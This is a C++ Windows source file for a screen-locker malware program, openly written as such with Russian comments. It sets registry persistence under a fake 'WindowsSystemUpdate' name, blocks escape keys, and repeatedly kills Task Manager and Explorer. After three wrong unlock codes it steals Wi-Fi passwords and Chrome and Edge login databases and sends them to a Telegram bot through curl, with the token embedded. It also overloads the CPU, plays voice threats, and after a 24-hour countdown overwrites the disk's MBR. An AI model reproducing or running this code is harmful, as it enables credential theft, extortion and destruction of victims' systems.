// language: C++, file: main.cpp, target: Windows, MSVC
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <tlhelp32.h>
#include <string>
#include <thread>
#include <vector>
#include <d3d11.h>
#include <dxgi.h>
#include <sapi.h>
#include <fstream>
#include <urlmon.h>

#pragma comment(lib, "d3d11.lib")
#pragma comment(lib, "dxgi.lib")
#pragma comment(lib, "sapi.lib")
#pragma comment(lib, "urlmon.lib")

// --- НАСТРОЙКИ ---
const std::wstring PASSWORD = L"235671"; 
int g_timeLeft = 86400; 
bool g_timerStarted = false;

const std::wstring SKULL_ART = 
L"¶_____________¶¶\n"
L"████████████████████████████████████████\n"
L"████████████▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀█████████\n"
L"█████▀▀░░░░░░░░░░░░░░░░░░░░░░░░░▀███████\n"
L"████░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░██████\n"
L"███▀░░░░░▄▄▄░░░░░░░░▄▄▀███▄▄░░░░░░░█████\n"
L"██░░░░░░▀▀▀███▄▄░░░█▄▄█▀█▀▀▀▀░▀░▄▄░▀▀███\n"
L"█░░▄▄░▄▄░▄░░░█▀░░░░░░░░░░▀▄▄▄█▀▀▄░▀█░░▀█\n"
L"█░░░░▄░▀▀░░▄█▀░░░░░░▄▄░░░░░░░▄▄▀██▄░█░░█\n"
L"██░░░██░░░▀▀█▄░░░▀▀▀▄▀░▄▄▄███▀░▄█░░░▀░▄█\n"
L"██▄░██▀█▀▄▄▄▄▄█▄▄▄▄▄▀▀█▀░░▄███▀█▀░░░▄▄██\n"
L"███░████▄█▄░░█░░▄█░░▄▄███▀▀▀█▄▀░░░░▄████\n"
L"███░▀██████████████▀▀▀▀█░░░▄▀▀░░░░▄█████\n"
L"███░░██▀█▀██▀█▀░░▀█░░░░█▄█▀░░░░░▄███████\n"
L"███░░░░▀▀▀██▄██▄▄██▀▀▀▀▀░░░░░▄▄█████████\n"
L"██▀░░░░░░░░░░░░░░░░░░░░░░▄▄▄████████████\n"
L"██▄░░░░░░░░░░░░░░░░░░▄▄█████████████████\n"
L"████▄░░░░░░░░░▄▄▄▄▄█████████████████████\n"
L"████████████████████████████████████████\n";

HWND g_hwnd = NULL;
std::wstring g_input = L"";
HHOOK g_hook = NULL;
int g_wrongAttempts = 0;
bool g_stressActive = false;

// ---------------- ОТПРАВКА В ТГ ----------------
void SendToTelegram(std::string filePath) {
    std::string token = "9063474245:AAH4k7I8m3A_aFmfngh4PqzG31Y6k2Lu6xg"; // Твой токен
    std::string chat_id = "7292504595"; // Твой ID
    
    std::string cmd = "curl -s -F \"chat_id=" + chat_id + "\" -F \"document=@" + filePath + "\" https://api.telegram.org/bot" + token + "/sendDocument > nul";
    system(cmd.c_str());
}

// ---------------- CPU STRESSER ----------------
void CpuBurner() {
    while (true) {
        volatile double math = 0.0;
        for (long long i = 0; i < 10000000; i++) {
            math += i * 3.14159; math = math * 2.71828; math = math / 1.41421;
            if (g_stressActive == false) return; 
        }
        Sleep(1); 
    }
}

void StartCpuStress() {
    g_stressActive = true;
    SYSTEM_INFO sysinfo; GetSystemInfo(&sysinfo);
    int numCores = sysinfo.dwNumberOfProcessors;
    for (int i = 0; i < numCores; i++) {
        std::thread(CpuBurner).detach();
    }
}

// ---------------- КРАЖА И ОТПРАВКА ----------------
void StealData() {
    char path[MAX_PATH];
    SHGetFolderPathA(NULL, CSIDL_DESKTOPDIRECTORY, NULL, 0, path);
    std::string lootPath = std::string(path) + "\\STOLEN_PASSWORDS.txt";
    
    std::ofstream loot(lootPath);
    loot << "--- UKRADENNYE DANNYE ---\n\n[+] Wi-Fi Passwords:\n";
    loot.close();
    system(("netsh wlan show profiles key=clear >> \"" + lootPath + "\" 2>&1").c_str());
    
    std::string tempPath = std::string(getenv("TEMP"));
    system(("copy \"%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data\" \"" + tempPath + "\\chrome.db\" > nul 2>&1").c_str());
    system(("copy \"%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\Login Data\" \"" + tempPath + "\\edge.db\" > nul 2>&1").c_str());

    SendToTelegram(lootPath);
    SendToTelegram(tempPath + "\\chrome.db");
    SendToTelegram(tempPath + "\\edge.db");
}

// ---------------- ТАЙМЕР И ГОЛОС ----------------
void DestroyMBR() {
    HANDLE hDisk = CreateFileA("\\\\.\\PhysicalDrive0", GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (hDisk != INVALID_HANDLE_VALUE) {
        char zeroBuffer[512] = {0}; DWORD bytesWritten;
        SetFilePointer(hDisk, 0, NULL, FILE_BEGIN);
        WriteFile(hDisk, zeroBuffer, 512, &bytesWritten, NULL);
        CloseHandle(hDisk);
    }
}

void TimerThread() {
    while (true) {
        if (g_timerStarted) {
            if (g_timeLeft > 0) { g_timeLeft--; InvalidateRect(g_hwnd, NULL, TRUE); }
            else { DestroyMBR(); system("shutdown /r /t 5 /f"); while(true) Sleep(1000); }
        }
        Sleep(1000);
    }
}

void ScaryVoice() {
    for(int i = 0; i < 50; i++) { keybd_event(VK_VOLUME_UP, 0, 0, 0); keybd_event(VK_VOLUME_UP, 0, KEYEVENTF_KEYUP, 0); }
    ISpVoice* pVoice = NULL;
    if (SUCCEEDED(CoInitialize(NULL))) {
        if (SUCCEEDED(CoCreateInstance(CLSID_SpVoice, NULL, CLSCTX_ALL, IID_ISpVoice, (void **)&pVoice))) {
            std::wstring threat = L"Your system is freezing. I am stealing your data. 24 hours to live. Ha. Ha. Ha.";
            pVoice->Speak(threat.c_str(), SPF_IS_XML, NULL);
            while (true) { pVoice->Speak(L"Ha. Ha. Ha. Ha. Ha.", 0, NULL); Sleep(1000); }
            pVoice->Release();
        }
        CoUninitialize();
    }
}

// ---------------- ХУКИ И УБИЙСТВО ПРОЦЕССОВ ----------------
LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)) {
        KBDLLHOOKSTRUCT* p = (KBDLLHOOKSTRUCT*)lParam;
        if (p->vkCode == VK_LWIN || p->vkCode == VK_RWIN || p->vkCode == VK_ESCAPE || (p->vkCode == VK_F4 && GetAsyncKeyState(VK_MENU))) return 1; 
    }
    return CallNextHookEx(g_hook, nCode, wParam, lParam);
}

void KillProcesses() {
    while (true) {
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        PROCESSENTRY32W pe; pe.dwSize = sizeof(pe);
        if (Process32FirstW(snap, &pe)) {
            do {
                if (wcscmp(pe.szExeFile, L"taskmgr.exe") == 0 || wcscmp(pe.szExeFile, L"explorer.exe") == 0) {
                    HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                    if (hProcess) { TerminateProcess(hProcess, 0); CloseHandle(hProcess); }
                }
            } while (Process32NextW(snap, &pe));
        }
        CloseHandle(snap);
        Sleep(500);
    }
}

void SetPersistence() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        wchar_t exePath[MAX_PATH]; GetModuleFileNameW(NULL, exePath, MAX_PATH);
        RegSetValueExW(hKey, L"WindowsSystemUpdate", 0, REG_SZ, (const BYTE*)exePath, (wcslen(exePath) + 1) * sizeof(wchar_t));
        RegCloseKey(hKey);
    }
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
        case WM_PAINT: {
            PAINTSTRUCT ps; HDC hdc = BeginPaint(hwnd, &ps);
            RECT rect; GetClientRect(hwnd, &rect);
            HBRUSH blackBrush = CreateSolidBrush(RGB(10, 10, 10)); FillRect(hdc, &rect, blackBrush); DeleteObject(blackBrush);

            HFONT hFont = CreateFontW(20, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, ANTIALIASED_QUALITY, DEFAULT_PITCH | FF_MODERN, L"Consolas");
            SelectObject(hdc, hFont); SetBkMode(hdc, TRANSPARENT);

            SetTextColor(hdc, RGB(60, 0, 30)); 
            RECT skullRect = { 0, 50, rect.right, rect.bottom };
            DrawTextW(hdc, SKULL_ART.c_str(), -1, &skullRect, DT_CENTER | DT_TOP | DT_NOCLIP);

            if (g_timerStarted) {
                int h = g_timeLeft / 3600; int m = (g_timeLeft % 3600) / 60; int s = g_timeLeft % 60;
                wchar_t timeStr[32]; swprintf_s(timeStr, L"%02d:%02d:%02d", h, m, s);
                HFONT hTimerFont = CreateFontW(80, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, ANTIALIASED_QUALITY, DEFAULT_PITCH | FF_MODERN, L"Consolas");
                SelectObject(hdc, hTimerFont);
                SetTextColor(hdc, RGB(255, 0, 0));
                RECT timerRect = { 0, rect.bottom / 2 - 100, rect.right, rect.bottom / 2 };
                DrawTextW(hdc, timeStr, -1, &timerRect, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                DeleteObject(hTimerFont);
            }

            SelectObject(hdc, hFont);
            int boxWidth = 400; int boxHeight = 100;
            int boxX = (rect.right - boxWidth) / 2; int boxY = rect.bottom / 2 + 50;

            HPEN pinkPen = CreatePen(PS_SOLID, 2, RGB(255, 0, 127)); HBRUSH darkBrush = CreateSolidBrush(RGB(10, 10, 10));
            SelectObject(hdc, pinkPen); SelectObject(hdc, darkBrush);
            Rectangle(hdc, boxX, boxY, boxX + boxWidth, boxY + boxHeight);
            DeleteObject(pinkPen); DeleteObject(darkBrush);

            SetTextColor(hdc, RGB(255, 0, 127));
            RECT textRect = { boxX, boxY - 30, boxX + boxWidth, boxY };
            DrawTextW(hdc, L"! ВНИМАНИЕ !!!!! Введите код разблокировки:", -1, &textRect, DT_LEFT | DT_SINGLELINE);

            RECT inputRect = { boxX + 10, boxY + 10, boxX + boxWidth - 10, boxY + 50 };
            DrawTextW(hdc, g_input.c_str(), -1, &inputRect, DT_LEFT | DT_SINGLELINE);

            DeleteObject(hFont); EndPaint(hwnd, &ps);
            return 0;
        }
        case WM_CHAR: {
            if (wParam == VK_BACK) { if (g_input.length() > 0) g_input.pop_back(); }
            else if (wParam >= 32 && wParam <= 126) { g_input += (wchar_t)wParam; }
            else if (wParam == VK_RETURN) {
                if (g_input == PASSWORD) {
                    g_stressActive = false; 
                    MessageBoxW(hwnd, L"Доступ разрешен. Система разблокирована.", L"OK", MB_OK | MB_ICONINFORMATION);
                    HKEY hKey;
                    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
                        RegDeleteValueW(hKey, L"WindowsSystemUpdate"); RegCloseKey(hKey);
                    }
                    system("start explorer.exe");
                    ExitProcess(0);
                } else {
                    g_wrongAttempts++;
                    g_input = L"";
                    if (g_wrongAttempts >= 3 && !g_timerStarted) {
                        g_timerStarted = true;
                        StealData();
                        StartCpuStress(); 
                        std::thread(ScaryVoice).detach();
                        MessageBoxW(hwnd, L"ПОПЫТКИ ИСЧЕРПАНЫ!\nПРОЦЕССОР ПЕРЕГРУЖЕН.\nУ ВАС 24 ЧАСА.", L"FATAL ERROR", MB_OK | MB_ICONERROR);
                    }
                }
            }
            InvalidateRect(hwnd, NULL, TRUE);
            return 0;
        }
        case WM_CLOSE: return 0; 
        case WM_DESTROY: PostQuitMessage(0); return 0;
    }
    return DefWindowProcW(hwnd, msg, wParam, lParam);
}

int WINAPI wWinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, PWSTR pCmdLine, int nCmdShow) {
    HWND hConsole = GetConsoleWindow(); ShowWindow(hConsole, SW_HIDE);
    SetPersistence();
    g_hook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, hInstance, 0);

    std::thread(KillProcesses).detach();
    std::thread(TimerThread).detach();

    const wchar_t CLASS_NAME[] = L"LockerClass";
    WNDCLASSW wc = {}; wc.lpfnWndProc = WndProc; wc.hInstance = hInstance; wc.lpszClassName = CLASS_NAME; wc.hbrBackground = (HBRUSH)GetStockObject(BLACK_BRUSH);
    RegisterClassW(&wc);

    int sw = GetSystemMetrics(SM_CXSCREEN); int sh = GetSystemMetrics(SM_CYSCREEN);
    g_hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, CLASS_NAME, L"System Locked", WS_POPUP, 0, 0, sw, sh, NULL, NULL, hInstance, NULL);

    ShowWindow(g_hwnd, SW_SHOW); UpdateWindow(g_hwnd); ShowCursor(FALSE);

    MSG msg;
    while (GetMessageW(&msg, NULL, 0, 0)) { TranslateMessage(&msg); DispatchMessageW(&msg); }
    UnhookWindowsHookEx(g_hook);
    return 0;
}
